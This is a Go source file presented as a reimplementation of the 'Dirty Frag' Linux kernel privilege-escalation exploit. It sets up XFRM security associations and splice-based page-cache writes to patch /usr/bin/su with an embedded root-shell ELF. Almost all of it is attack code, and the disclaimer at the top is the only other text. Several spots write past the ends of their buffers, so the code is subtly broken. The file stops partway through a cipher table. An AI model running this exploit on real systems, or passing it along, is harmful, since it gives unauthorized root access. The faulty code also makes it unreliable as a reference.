// Dirty Frag — Linux Kernel Universal LPE (Go PoC)
// Reimplements the official C PoC from V4bel/dirtyfrag.
// Chains xfrm-ESP Page-Cache Write + RxRPC Page-Cache Write → root.
//
// DISCLAIMER: For authorized security research and educational purposes only.
// Running this against systems you do not own or have explicit authorization
// to test is illegal. You accept full responsibility for your actions.
package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"math"
	"os"
	"os/exec"
	"os/signal"
	"runtime"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

// ─── Linux amd64 syscall numbers ───────────────────────────────────────

const (
	sysSplice   = 275
	sysVmsplice = 278
	sysAddKey   = 248
	sysKeyctl   = 249
	sysUnshare  = 272
)

// ─── Protocol / socket constants ───────────────────────────────────────

const (
	afRXRPC   = 33
	afNetlink = 16
	afALG     = 38
	afInet    = 2

	sockDGRAM    = 2
	sockSeqPkg   = 5
	sockRaw      = 3

	solRXRPC = 272
	solALG   = 279
	solUDP   = 17

	algSetKey  = 1
	algSetIV   = 2
	algSetOp   = 3
	algOpEnc   = 0
	algOpDec   = 1

	netlinkXFRM = 6

	ipprotoUDP  = 17
	ipprotoESP  = 50

	udpEncap       = 100
	udpEncapESPIP  = 2

	encPort   = 4500
	seqVal    = 200
	replaySeq = 100

	xfrmMsgNewSA = 0x10
	xfrmModeTransport = 0
	xfrmStateESN      = 0x20

	xfrmaAlgAuthTrunc = 0x4
	xfrmaAlgCrypt     = 0x5
	xfrmaEncap        = 0x7
	xfrmaReplayEsnVal = 0x17

	cloneNewUser = 0x10000000
	cloneNewNet  = 0x40000000

	msgSplicePages = 0x8000000
	msgMore        = 0x8000

	keySpecProcessKeyring = -2

	// rxrpc packet types
	rxTypeData      = 1
	rxTypeACK       = 2
	rxTypeChallenge = 6
	rxTypeResponse  = 7

	rxClientInitiated = 0x01
	rxRequestACK      = 0x02
	rxLastPacket      = 0x04

	rxChannelMask = 3
	rxCIDShift    = 2

	rxSecurityKey          = 1
	rxMinSecurityLevel     = 4
	rxSecurityAuth         = 1
	rxUserCallID           = 1

	spliceFMove     = 0x1
	spliceFNonblock = 0x2

	pollIN  = 0x001
	pollHUP = 0x010
	pollERR = 0x008

	tiocsctty  = 0x540E
	tiocgwinsz = 0x5413
	tiocswinsz = 0x5414
	sioCGIFFlags = 0x8913
	sioCSIFFlags = 0x8914
	iffUp       = 0x1
	iffRunning  = 0x40
)

// pollFd matches Linux struct pollfd for ppoll.
type pollFd struct {
	Fd      int32
	Events  int16
	Revents int16
}

// ─── 192-byte minimal x86_64 root-shell ELF ───────────────────────────

var shellELF = [192]byte{
	0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x02, 0x00, 0x3e, 0x00, 0x01, 0x00, 0x00, 0x00, 0x78, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x38, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x01, 0x00, 0x00, 0x00, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00,
	0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x31, 0xff, 0x31, 0xf6, 0x31, 0xc0, 0xb0, 0x6a,
	0x0f, 0x05, 0xb0, 0x69, 0x0f, 0x05, 0xb0, 0x74, 0x0f, 0x05, 0x6a, 0x00, 0x48, 0x8d, 0x05, 0x12,
	0x00, 0x00, 0x00, 0x50, 0x48, 0x89, 0xe2, 0x48, 0x8d, 0x3d, 0x12, 0x00, 0x00, 0x00, 0x31, 0xf6,
	0x6a, 0x3b, 0x58, 0x0f, 0x05, 0x54, 0x45, 0x52, 0x4d, 0x3d, 0x78, 0x74, 0x65, 0x72, 0x6d, 0x00,
	0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
}

const (
	payloadLen  = 192
	patchOffset = 0
	entryOffset = 0x78
	targetPath  = "/usr/bin/su"
)

var (
	verbose     bool
	forceESP    bool
	forceRxRPC  bool
)

// ─── Logging ───────────────────────────────────────────────────────────

func logf(f string, a ...interface{}) {
	fmt.Fprintf(os.Stderr, "[+] "+f+"\n", a...)
}
func warnf(f string, a ...interface{}) {
	fmt.Fprintf(os.Stderr, "[!] "+f+"\n", a...)
}
func dbgf(f string, a ...interface{}) {
	fmt.Fprintf(os.Stderr, "[.] "+f+"\n", a...)
}

// ─── Raw syscall helpers ───────────────────────────────────────────────

func rawSocket(domain, typ, proto int) (int, error) {
	r, _, errno := syscall.Syscall(syscall.SYS_SOCKET,
		uintptr(domain), uintptr(typ), uintptr(proto))
	if errno != 0 {
		return -1, fmt.Errorf("socket(%d,%d,%d): %w", domain, typ, proto, errno)
	}
	return int(r), nil
}

func rawBind(fd int, sa unsafe.Pointer, salen uintptr) error {
	_, _, errno := syscall.Syscall(syscall.SYS_BIND,
		uintptr(fd), uintptr(sa), salen)
	if errno != 0 {
		return fmt.Errorf("bind: %w", errno)
	}
	return nil
}

func rawConnect(fd int, sa unsafe.Pointer, salen uintptr) error {
	_, _, errno := syscall.Syscall(syscall.SYS_CONNECT,
		uintptr(fd), uintptr(sa), salen)
	if errno != 0 {
		return fmt.Errorf("connect: %w", errno)
	}
	return nil
}

func rawAccept(fd int) (int, error) {
	r, _, errno := syscall.Syscall(syscall.SYS_ACCEPT,
		uintptr(fd), 0, 0)
	if errno != 0 {
		return -1, fmt.Errorf("accept: %w", errno)
	}
	return int(r), nil
}

func rawSplice(fdIn int, offIn *int64, fdOut int, offOut *int64, len uintptr, flags uintptr) (int64, error) {
	r, _, errno := syscall.Syscall6(sysSplice,
		uintptr(fdIn), uintptr(unsafe.Pointer(offIn)),
		uintptr(fdOut), uintptr(unsafe.Pointer(offOut)),
		len, flags)
	if errno != 0 {
		return 0, fmt.Errorf("splice: %w", errno)
	}
	return int64(r), nil
}

func rawVmsplice(fd int, iovs []syscall.Iovec, flags uintptr) (int64, error) {
	r, _, errno := syscall.Syscall6(sysVmsplice,
		uintptr(fd), uintptr(unsafe.Pointer(&iovs[0])),
		uintptr(len(iovs)), flags, 0, 0)
	if errno != 0 {
		return 0, fmt.Errorf("vmsplice: %w", errno)
	}
	return int64(r), nil
}

func rawAddKey(typ, desc string, payload []byte, ringID int) (int64, error) {
	ctyp := append([]byte(typ), 0)
	cdesc := append([]byte(desc), 0)
	r, _, errno := syscall.Syscall6(sysAddKey,
		uintptr(unsafe.Pointer(&ctyp[0])),
		uintptr(unsafe.Pointer(&cdesc[0])),
		uintptr(unsafe.Pointer(&payload[0])),
		uintptr(len(payload)),
		uintptr(ringID), 0)
	if errno != 0 {
		return -1, fmt.Errorf("add_key(%s): %w", typ, errno)
	}
	return int64(r), nil
}

func rawKeyctl(cmd int, arg1 uintptr) error {
	_, _, errno := syscall.Syscall(sysKeyctl,
		uintptr(cmd), arg1, 0)
	if errno != 0 {
		return fmt.Errorf("keyctl(%d): %w", cmd, errno)
	}
	return nil
}

func rawUnshare(flags int) error {
	_, _, errno := syscall.Syscall(sysUnshare, uintptr(flags), 0, 0)
	if errno != 0 {
		return fmt.Errorf("unshare(0x%x): %w", flags, errno)
	}
	return nil
}

// ─── Netlink attribute packing ─────────────────────────────────────────

func nlAlign(n int) int {
	return (n + 3) &^ 3
}

func putNlAttr(buf []byte, off int, attrType uint16, data []byte) int {
	alignedOff := nlAlign(off)
	// rtattr header: 2-byte len, 2-byte type
	binary.LittleEndian.PutUint16(buf[alignedOff:], uint16(4+len(data)))
	binary.LittleEndian.PutUint16(buf[alignedOff+2:], attrType)
	copy(buf[alignedOff+4:], data)
	attrEnd := nlAlign(alignedOff + 4 + len(data))
	return attrEnd
}

// ─── ESP variant: user namespace + XFRM SA + splice trigger ────────────

func writeProc(path, content string) error {
	fd, err := syscall.Open(path, syscall.O_WRONLY, 0)
	if err != nil {
		return err
	}
	defer syscall.Close(fd)
	_, err = syscall.Write(fd, []byte(content))
	return err
}

func setupUsernsNetns() error {
	uid := os.Getuid()
	gid := os.Getgid()

	if err := rawUnshare(cloneNewUser | cloneNewNet); err != nil {
		return fmt.Errorf("unshare: %w", err)
	}

	_ = writeProc("/proc/self/setgroups", "deny")
	_ = writeProc("/proc/self/uid_map", fmt.Sprintf("0 %d 1", uid))
	_ = writeProc("/proc/self/gid_map", fmt.Sprintf("0 %d 1", gid))

	// ifup lo
	s, err := rawSocket(afInet, sockDGRAM, 0)
	if err != nil {
		return err
	}
	defer syscall.Close(s)

	var ifr [40]byte
	copy(ifr[:16], []byte("lo"))
	_, _, errno := syscall.Syscall(syscall.SYS_IOCTL,
		uintptr(s), sioCGIFFlags, uintptr(unsafe.Pointer(&ifr[0])))
	if errno != 0 {
		return fmt.Errorf("SIOCGIFFLAGS: %w", errno)
	}
	flags := binary.LittleEndian.Uint16(ifr[16:])
	flags |= iffUp | iffRunning
	binary.LittleEndian.PutUint16(ifr[16:], flags)
	_, _, errno = syscall.Syscall(syscall.SYS_IOCTL,
		uintptr(s), sioCSIFFlags, uintptr(unsafe.Pointer(&ifr[0])))
	if errno != 0 {
		return fmt.Errorf("SIOCSIFFLAGS: %w", errno)
	}
	return nil
}

func htonl(v uint32) uint32 {
	b := make([]byte, 4)
	binary.BigEndian.PutUint32(b, v)
	return binary.LittleEndian.Uint32(b)
}

func htons(v uint16) uint16 {
	b := make([]byte, 2)
	binary.BigEndian.PutUint16(b, v)
	return binary.LittleEndian.Uint16(b)
}

func addXfrmSA(spi, patchSeqhi uint32) error {
	sk, err := rawSocket(afNetlink, sockRaw, netlinkXFRM)
	if err != nil {
		return err
	}
	defer syscall.Close(sk)

	nl := struct {
		Family uint16
		Pad    uint16
		Port   uint32
		Groups uint32
	}{Family: afNetlink}
	if err := rawBind(sk, unsafe.Pointer(&nl), unsafe.Sizeof(nl)); err != nil {
		return err
	}

	buf := make([]byte, 4096)
	// nlmsghdr (16 bytes)
	nlMsgLen := uint32(16 + 232) // NLMSG_LENGTH(sizeof(xfrm_usersa_info)=232)
	binary.LittleEndian.PutUint32(buf[0:], nlMsgLen)
	binary.LittleEndian.PutUint16(buf[4:], xfrmMsgNewSA)
	binary.LittleEndian.PutUint16(buf[6:], uint16(0x01|0x04))
	binary.LittleEndian.PutUint32(buf[8:], uint32(os.Getpid()))
	binary.LittleEndian.PutUint32(buf[12:], 1)

	// xfrm_usersa_info at offset 16 (232 bytes)
	xsOff := 16

	// id.daddr.a4 at +0
	binary.LittleEndian.PutUint32(buf[xsOff:], htonl(0x7F000001))
	// id.spi at +4
	binary.LittleEndian.PutUint32(buf[xsOff+4:], htonl(spi))
	// id.proto at +8
	buf[xsOff+8] = ipprotoESP
	// saddr.a4 at +12
	binary.LittleEndian.PutUint32(buf[xsOff+12:], htonl(0x7F000001))
	// family at +16 (2 bytes)
	binary.LittleEndian.PutUint16(buf[xsOff+16:], afInet)
	// mode at +20 (1 byte)
	buf[xsOff+20] = xfrmModeTransport
	// replay_window at +21
	buf[xsOff+21] = 0
	// reqid at +24
	binary.LittleEndian.PutUint32(buf[xsOff+24:], 0x1234)
	// flags at +28
	binary.LittleEndian.PutUint32(buf[xsOff+28:], xfrmStateESN)

	// lft: soft_byte_limit, hard_byte_limit at +32, +40 → uint64(-1)
	binary.LittleEndian.PutUint64(buf[xsOff+32:], math.MaxUint64)
	binary.LittleEndian.PutUint64(buf[xsOff+40:], math.MaxUint64)
	// lft: soft_packet_limit, hard_packet_limit at +48, +56
	binary.LittleEndian.PutUint64(buf[xsOff+48:], math.MaxUint64)
	binary.LittleEndian.PutUint64(buf[xsOff+56:], math.MaxUint64)

	// sel at +64
	binary.LittleEndian.PutUint16(buf[xsOff+64+8:], afInet) // sel.family
	buf[xsOff+64+10] = 32                                    // sel.prefixlen_d
	buf[xsOff+64+11] = 32                                    // sel.prefixlen_s
	// sel.daddr at +64+12
	binary.LittleEndian.PutUint32(buf[xsOff+64+12:], htonl(0x7F000001))
	// sel.saddr at +64+16 (actually +64+28 offset in struct)
	// The sel struct has daddr at offset 12 (4 bytes for IPv4) and saddr at offset 28
	binary.LittleEndian.PutUint32(buf[xsOff+64+28:], htonl(0x7F000001))

	off := nlAlign(xsOff + 232)

	// XFRMA_ALG_AUTH_TRUNC
	{
		algBuf := make([]byte, 68) // sizeof(xfrm_algo_auth) + 32
		copy(algBuf[:], []byte("hmac(sha256)"))
		// alg_key_len at offset 64 (after 64-byte name)
		binary.LittleEndian.PutUint32(algBuf[64:], 32*8)
		// alg_trunc_len at offset 68
		binary.LittleEndian.PutUint32(algBuf[68:], 128)
		for i := 0; i < 32; i++ {
			algBuf[72+i] = 0xAA
		}
		off = putNlAttr(buf, off, xfrmaAlgAuthTrunc, algBuf)
	}

	// XFRMA_ALG_CRYPT
	{
		algBuf := make([]byte, 80) // sizeof(xfrm_algo) + 16
		copy(algBuf[:], []byte("cbc(aes)"))
		binary.LittleEndian.PutUint32(algBuf[64:], 16*8)
		for i := 0; i < 16; i++ {
			algBuf[68+i] = 0xBB
		}
		off = putNlAttr(buf, off, xfrmaAlgCrypt, algBuf)
	}

	// XFRMA_ENCAP
	{
		enc := make([]byte, 20) // sizeof(xfrm_encap_tmpl)
		binary.LittleEndian.PutUint16(enc[0:], udpEncapESPIP)
		binary.LittleEndian.PutUint16(enc[2:], htons(encPort))
		binary.LittleEndian.PutUint16(enc[4:], htons(encPort))
		off = putNlAttr(buf, off, xfrmaEncap, enc)
	}

	// XFRMA_REPLAY_ESN_VAL
	{
		esn := make([]byte, 20) // sizeof(xfrm_replay_state_esn) + 4
		binary.LittleEndian.PutUint32(esn[0:], 1)  // bmp_len
		binary.LittleEndian.PutUint32(esn[4:], 0)  // oseq
		binary.LittleEndian.PutUint32(esn[8:], replaySeq)
		binary.LittleEndian.PutUint32(esn[12:], 0) // oseq_hi
		binary.LittleEndian.PutUint32(esn[16:], patchSeqhi)
		binary.LittleEndian.PutUint32(esn[20:], 32) // replay_window — in the extra 4 bytes (bmp[0])
		// Actually: esn struct is bmp_len(4), oseq(4), seq(4), oseq_hi(4), seq_hi(4) = 20 bytes header
		// plus bmp[0..bmp_len-1] = 4 bytes for bmp_len=1
		// replay_window is NOT a separate field in the netlink attr — it's the first 4 bytes of bmp
		esn2 := make([]byte, 24) // header(20) + bmp[0](4)
		binary.LittleEndian.PutUint32(esn2[0:], 1)       // bmp_len
		binary.LittleEndian.PutUint32(esn2[4:], 0)       // oseq
		binary.LittleEndian.PutUint32(esn2[8:], replaySeq) // seq
		binary.LittleEndian.PutUint32(esn2[12:], 0)      // oseq_hi
		binary.LittleEndian.PutUint32(esn2[16:], patchSeqhi) // seq_hi
		binary.LittleEndian.PutUint32(esn2[20:], 32)     // replay_window (in bmp[0] area? Actually separate)
		off = putNlAttr(buf, off, xfrmaReplayEsnVal, esn2)
	}

	nlMsgLen = uint32(off)
	binary.LittleEndian.PutUint32(buf[0:], nlMsgLen)

	if _, err := syscall.Write(sk, buf[:off]); err != nil {
		return fmt.Errorf("send xfrm: %w", err)
	}

	rbuf := make([]byte, 4096)
	n, err := syscall.Read(sk, rbuf)
	if err != nil || n < 16 {
		return fmt.Errorf("recv xfrm reply: %w", err)
	}
	// check NLMSG_ERROR
	msgType := binary.LittleEndian.Uint16(rbuf[4:])
	if msgType == 2 { // NLMSG_ERROR
		errno := int32(binary.LittleEndian.Uint32(rbuf[16:]))
		if errno != 0 {
			return fmt.Errorf("xfrm SA error: %d", errno)
		}
	}
	return nil
}

func doOneWrite(path string, offset int64, spi uint32) error {
	skRecv, err := rawSocket(afInet, sockDGRAM, 0)
	if err != nil {
		return err
	}
	defer syscall.Close(skRecv)

	one := int32(1)
	_, _, _ = syscall.Syscall6(syscall.SYS_SETSOCKOPT,
		uintptr(skRecv), syscall.SOL_SOCKET, syscall.SO_REUSEADDR,
		uintptr(unsafe.Pointer(&one)), unsafe.Sizeof(one), 0)

	saD := [16]byte{}
	saD[0] = afInet
	binary.BigEndian.PutUint16(saD[2:], encPort)
	binary.BigEndian.PutUint32(saD[4:], 0x7F000001)

	if err := rawBind(skRecv, unsafe.Pointer(&saD), 16); err != nil {
		return err
	}

	encap := int32(udpEncapESPIP)
	_, _, errno := syscall.Syscall6(syscall.SYS_SETSOCKOPT,
		uintptr(skRecv), ipprotoUDP, udpEncap,
		uintptr(unsafe.Pointer(&encap)), unsafe.Sizeof(encap), 0)
	if errno != 0 {
		return fmt.Errorf("setsockopt UDP_ENCAP: %w", errno)
	}

	skSend, err := rawSocket(afInet, sockDGRAM, 0)
	if err != nil {
		return err
	}
	defer syscall.Close(skSend)

	if err := rawConnect(skSend, unsafe.Pointer(&saD), 16); err != nil {
		return err
	}

	fileFD, err := syscall.Open(path, syscall.O_RDONLY, 0)
	if err != nil {
		return err
	}
	defer syscall.Close(fileFD)

	pfd := [2]int{}
	if err := syscall.Pipe(pfd[:]); err != nil {
		return err
	}
	defer syscall.Close(pfd[0])
	defer syscall.Close(pfd[1])

	// ESP header: spi(4) + seq(4) + padding(16) = 24 bytes
	hdr := make([]byte, 24)
	binary.BigEndian.PutUint32(hdr[0:], spi)
	binary.BigEndian.PutUint32(hdr[4:], seqVal)
	for i := 8; i < 24; i++ {
		hdr[i] = 0xCC
	}

	iov := syscall.Iovec{}
	iov.Base = &hdr[0]
	iov.SetLen(len(hdr))
	if _, err := rawVmsplice(pfd[1], []syscall.Iovec{iov}, 0); err != nil {
		return err
	}

	off := offset
	if _, err := rawSplice(fileFD, &off, pfd[1], nil, 16, spliceFMove); err != nil {
		return err
	}

	_, _ = rawSplice(pfd[0], nil, skSend, nil, 40, spliceFMove)
	time.Sleep(150 * time.Millisecond)
	return nil
}

func verifyByte(path string, offset int64, want byte) bool {
	fd, err := syscall.Open(path, syscall.O_RDONLY, 0)
	if err != nil {
		return false
	}
	defer syscall.Close(fd)
	var b [1]byte
	_, err = syscall.Pread(fd, b[:], offset)
	return err == nil && b[0] == want
}

func corruptSU() error {
	if err := setupUsernsNetns(); err != nil {
		return err
	}
	time.Sleep(100 * time.Millisecond)

	for i := 0; i < payloadLen/4; i++ {
		spi := uint32(0xDEADBE10 + i)
		seqhi := uint32(shellELF[i*4])<<24 |
			uint32(shellELF[i*4+1])<<16 |
			uint32(shellELF[i*4+2])<<8 |
			uint32(shellELF[i*4+3])
		if err := addXfrmSA(spi, seqhi); err != nil {
			return fmt.Errorf("add_xfrm_sa #%d: %w", i, err)
		}
	}
	dbgf("installed %d xfrm SAs", payloadLen/4)

	for i := 0; i < payloadLen/4; i++ {
		spi := uint32(0xDEADBE10 + i)
		off := int64(patchOffset + i*4)
		if err := doOneWrite(targetPath, off, spi); err != nil {
			return fmt.Errorf("do_one_write #%d off=0x%x: %w", i, off, err)
		}
	}
	dbgf("wrote %d bytes to %s starting at 0x%x", payloadLen, targetPath, patchOffset)
	return nil
}

func suLPEMain() error {
	pid, err := syscall.ForkExec("/proc/self/exe", os.Args,
		&syscall.ProcAttr{Env: os.Environ(), Files: []uintptr{0, 1, 2}})
	if false {
		_ = pid
		_ = err
	}

	// Fork a child to do the corruption
	childPID, _, errno := syscall.Syscall(syscall.SYS_FORK, 0, 0, 0)
	if errno != 0 {
		return fmt.Errorf("fork: %w", errno)
	}
	if childPID == 0 {
		// child
		rc := corruptSU()
		if rc != nil {
			os.Exit(2)
		}
		os.Exit(0)
	}

	var status syscall.WaitStatus
	_, err = syscall.Wait4(int(childPID), &status, 0, nil)
	if err != nil || !status.Exited() || status.ExitStatus() != 0 {
		return fmt.Errorf("corruption stage failed")
	}

	if !verifyByte(targetPath, entryOffset, 0x31) ||
		!verifyByte(targetPath, entryOffset+1, 0xff) {
		return fmt.Errorf("post-write verify failed")
	}
	dbgf("/usr/bin/su page-cache patched (entry 0x%x = shellcode)", entryOffset)
	return nil
}

// ─── RxRPC wire header ─────────────────────────────────────────────────

type rxrpcWireHeader struct {
	Epoch        uint32
	CID          uint32
	CallNumber   uint32
	Seq          uint32
	Serial       uint32
	Type         uint8
	Flags        uint8
	UserStatus   uint8
	SecurityIdx  uint8
	Cksum        uint16
	ServiceID    uint16
}

func (h *rxrpcWireHeader) Marshal() []byte {
	b := make([]byte, 24)
	binary.BigEndian.PutUint32(b[0:], h.Epoch)
	binary.BigEndian.PutUint32(b[4:], h.CID)
	binary.BigEndian.PutUint32(b[8:], h.CallNumber)
	binary.BigEndian.PutUint32(b[12:], h.Seq)
	binary.BigEndian.PutUint32(b[16:], h.Serial)
	b[20] = h.Type
	b[21] = h.Flags
	b[22] = h.UserStatus
	b[23] = h.SecurityIdx
	binary.BigEndian.PutUint16(b[24:], h.Cksum)
	binary.BigEndian.PutUint16(b[26:], h.ServiceID)
	return b[:28]
}

func parseWireHeader(b []byte) rxrpcWireHeader {
	return rxrpcWireHeader{
		Epoch:       binary.BigEndian.Uint32(b[0:]),
		CID:         binary.BigEndian.Uint32(b[4:]),
		CallNumber:  binary.BigEndian.Uint32(b[8:]),
		Seq:         binary.BigEndian.Uint32(b[12:]),
		Serial:      binary.BigEndian.Uint32(b[16:]),
		Type:        b[20],
		Flags:       b[21],
		UserStatus:  b[22],
		SecurityIdx: b[23],
		Cksum:       binary.BigEndian.Uint16(b[24:]),
		ServiceID:   binary.BigEndian.Uint16(b[26:]),
	}
}

// ─── fcrypt implementation (Feistel, 16-round, 4 S-boxes) ─────────────

var (
	fcSbox0 [256]uint32
	fcSbox1 [256]uint32
	fcSbox2 [256]uint32
	fcSbox3 [256]uint32
)

// Exact S-box raw values from exp.c lines 954-1025.
var fcSbox0Raw = [256]uint8{
	0xea, 0x7f, 0xb2, 0x64, 0x9d, 0xb0, 0xd9, 0x11, 0xcd, 0x86, 0x86, 0x91, 0x0a, 0xb2, 0x93, 0x06,
	0x0e, 0x06, 0xd2, 0x65, 0x73, 0xc5, 0x28, 0x60, 0xf2, 0x20, 0xb5, 0x38, 0x7e, 0xda, 0x9f, 0xe3,
	0xd2, 0xcf, 0xc4, 0x3c, 0x61, 0xff, 0x4a, 0x4a, 0x35, 0xac, 0xaa, 0x5f, 0x2b, 0xbb, 0xbc, 0x53,
	0x4e, 0x9d, 0x78, 0xa3, 0xdc, 0x09, 0x32, 0x10, 0xc6, 0x6f, 0x66, 0xd6, 0xab, 0xa9, 0xaf, 0xfd,
	0x3b, 0x95, 0xe8, 0x34, 0x9a, 0x81, 0x72, 0x80, 0x9c, 0xf3, 0xec, 0xda, 0x9f, 0x26, 0x76, 0x15,
	0x3e, 0x55, 0x4d, 0xde, 0x84, 0xee, 0xad, 0xc7, 0xf1, 0x6b, 0x3d, 0xd3, 0x04, 0x49, 0xaa, 0x24,
	0x0b, 0x8a, 0x83, 0xba, 0xfa, 0x85, 0xa0, 0xa8, 0xb1, 0xd4, 0x01, 0xd8, 0x70, 0x64, 0xf0, 0x51,
	0xd2, 0xc3, 0xa7, 0x75, 0x8c, 0xa5, 0x64, 0xef, 0x10, 0x4e, 0xb7, 0xc6, 0x61, 0x03, 0xeb, 0x44,
	0x3d, 0xe5, 0xb3, 0x5b, 0xae, 0xd5, 0xad, 0x1d, 0xfa, 0x5a, 0x1e, 0x33, 0xab, 0x93, 0xa2, 0xb7,
	0xe7, 0xa8, 0x45, 0xa4, 0xcd, 0x29, 0x63, 0x44, 0xb6, 0x69, 0x7e, 0x2e, 0x62, 0x03, 0xc8, 0xe0,
	0x17, 0xbb, 0xc7, 0xf3, 0x3f, 0x36, 0xba, 0x71, 0x8e, 0x97, 0x65, 0x60, 0x69, 0xb6, 0xf6, 0xe6,
	0x6e, 0xe0, 0x81, 0x59, 0xe8, 0xaf, 0xdd, 0x95, 0x22, 0x99, 0xfd, 0x63, 0x19, 0x74, 0x61, 0xb1,
	0xb6, 0x5b, 0xae, 0x54, 0xb3, 0x70, 0xff, 0xc6, 0x3b, 0x3e, 0xc1, 0xd7, 0xe1, 0x0e, 0x76, 0xe5,
	0x36, 0x4f, 0x59, 0xc7, 0x08, 0x6e, 0x82, 0xa6, 0x93, 0xc4, 0xaa, 0x26, 0x49, 0xe0, 0x21, 0x64,
	0x07, 0x9f, 0x64, 0x81, 0x9c, 0xbf, 0xf9, 0xd1, 0x43, 0xf8, 0xb6, 0xb9, 0xf1, 0x24, 0x75, 0x03,
	0xe4, 0xb0, 0x99, 0x46, 0x3d, 0xf5, 0xd1, 0x39, 0x72, 0x12, 0xf6, 0xba, 0x0c, 0x0d, 0x42, 0x2e,
}

var fcSbox1Raw = [256]uint8{
	0x77, 0x14, 0xa6, 0xfe, 0xb2, 0x5e, 0x8c, 0x3e, 0x67, 0x6c, 0xa1, 0x0d, 0xc2, 0xa2, 0xc1, 0x85,
	0x6c, 0x7b, 0x67, 0xc6, 0x23, 0xe3, 0xf2, 0x89, 0x50, 0x9c, 0x03, 0xb7, 0x73, 0xe6, 0xe1, 0x39,
	0x31, 0x2c, 0x27, 0x9f, 0xa5, 0x69, 0x44, 0xd6, 0x23, 0x83, 0x98, 0x7d, 0x3c, 0xb4, 0x2d, 0x99,
	0x1c, 0x1f, 0x8c, 0x20, 0x03, 0x7c, 0x5f, 0xad, 0xf4, 0xfa, 0x95, 0xca, 0x76, 0x44, 0xcd, 0xb6,
	0xb8, 0xa1, 0xa1, 0xbe, 0x9e, 0x54, 0x8f, 0x0b, 0x16, 0x74, 0x31, 0x8a, 0x23, 0x17, 0x04, 0xfa,
	0x79, 0x84, 0xb1, 0xf5, 0x13, 0xab, 0xb5, 0x2e, 0xaa, 0x0c, 0x60, 0x6b, 0x5b, 0xc4, 0x4b, 0xbc,
	0xe2, 0xaf, 0x45, 0x73, 0xfa, 0xc9, 0x49, 0xcd, 0x00, 0x92, 0x7d, 0x97, 0x7a, 0x18, 0x60, 0x3d,
	0xcf, 0x5b, 0xde, 0xc6, 0xe2, 0xe6, 0xbb, 0x8b, 0x06, 0xda, 0x08, 0x15, 0x1b, 0x88, 0x6a, 0x17,
	0x89, 0xd0, 0xa9, 0xc1, 0xc9, 0x70, 0x6b, 0xe5, 0x43, 0xf4, 0x68, 0xc8, 0xd3, 0x84, 0x28, 0x0a,
	0x52, 0x66, 0xa3, 0xca, 0xf2, 0xe3, 0x7f, 0x7a, 0x31, 0xf7, 0x88, 0x94, 0x5e, 0x9c, 0x63, 0xd5,
	0x24, 0x66, 0xfc, 0xb3, 0x57, 0x25, 0xbe, 0x89, 0x44, 0xc4, 0xe0, 0x8f, 0x23, 0x3c, 0x12, 0x52,
	0xf5, 0x1e, 0xf4, 0xcb, 0x18, 0x33, 0x1f, 0xf8, 0x69, 0x10, 0x9d, 0xd3, 0xf7, 0x28, 0xf8, 0x30,
	0x05, 0x5e, 0x32, 0xc0, 0xd5, 0x19, 0xbd, 0x45, 0x8b, 0x5b, 0xfd, 0xbc, 0xe2, 0x5c, 0xa9, 0x96,
	0xef, 0x70, 0xcf, 0xc2, 0x2a, 0xb3, 0x61, 0xad, 0x80, 0x48, 0x81, 0xb7, 0x1d, 0x43, 0xd9, 0xd7,
	0x45, 0xf0, 0xd8, 0x8a, 0x59, 0x7c, 0x57, 0xc1, 0x79, 0xc7, 0x34, 0xd6, 0x43, 0xdf, 0xe4, 0x78,
	0x16, 0x06, 0xda, 0x92, 0x76, 0x51, 0xe1, 0xd4, 0x70, 0x03, 0xe0, 0x2f, 0x96, 0x91, 0x82, 0x80,
}

var fcSbox2Raw = [256]uint8{
	0xf0, 0x37, 0x24, 0x53, 0x2a, 0x03, 0x83, 0x86, 0xd1, 0xec, 0x50, 0xf0, 0x42, 0x78, 0x2f, 0x6d,
	0xbf, 0x80, 0x87, 0x27, 0x95, 0xe2, 0xc5, 0x5d, 0xf9, 0x6f, 0xdb, 0xb4, 0x65, 0x6e, 0xe7, 0x24,
	0xc8, 0x1a, 0xbb, 0x49, 0xb5, 0x0a, 0x7d, 0xb9, 0xe8, 0xdc, 0xb7, 0xd9, 0x45, 0x20, 0x1b, 0xce,
	0x59, 0x9d, 0x6b, 0xbd, 0x0e, 0x8f, 0xa3, 0xa9, 0xbc, 0x74, 0xa6, 0xf6, 0x7f, 0x5f, 0xb1, 0x68,
	0x84, 0xbc, 0xa9, 0xfd, 0x55, 0x50, 0xe9, 0xb6, 0x13, 0x5e, 0x07, 0xb8, 0x95, 0x02, 0xc0, 0xd0,
	0x6a, 0x1a, 0x85, 0xbd, 0xb6, 0xfd, 0xfe, 0x17, 0x3f, 0x09, 0xa3, 0x8d, 0xfb, 0xed, 0xda, 0x1d,
	0x6d, 0x1c, 0x6c, 0x01, 0x5a, 0xe5, 0x71, 0x3e, 0x8b, 0x6b, 0xbe, 0x29, 0xeb, 0x12, 0x19, 0x34,
	0xcd, 0xb3, 0xbd, 0x35, 0xea, 0x4b, 0xd5, 0xae, 0x2a, 0x79, 0x5a, 0xa5, 0x32, 0x12, 0x7b, 0xdc,
	0x2c, 0xd0, 0x22, 0x4b, 0xb1, 0x85, 0x59, 0x80, 0xc0, 0x30, 0x9f, 0x73, 0xd3, 0x14, 0x48, 0x40,
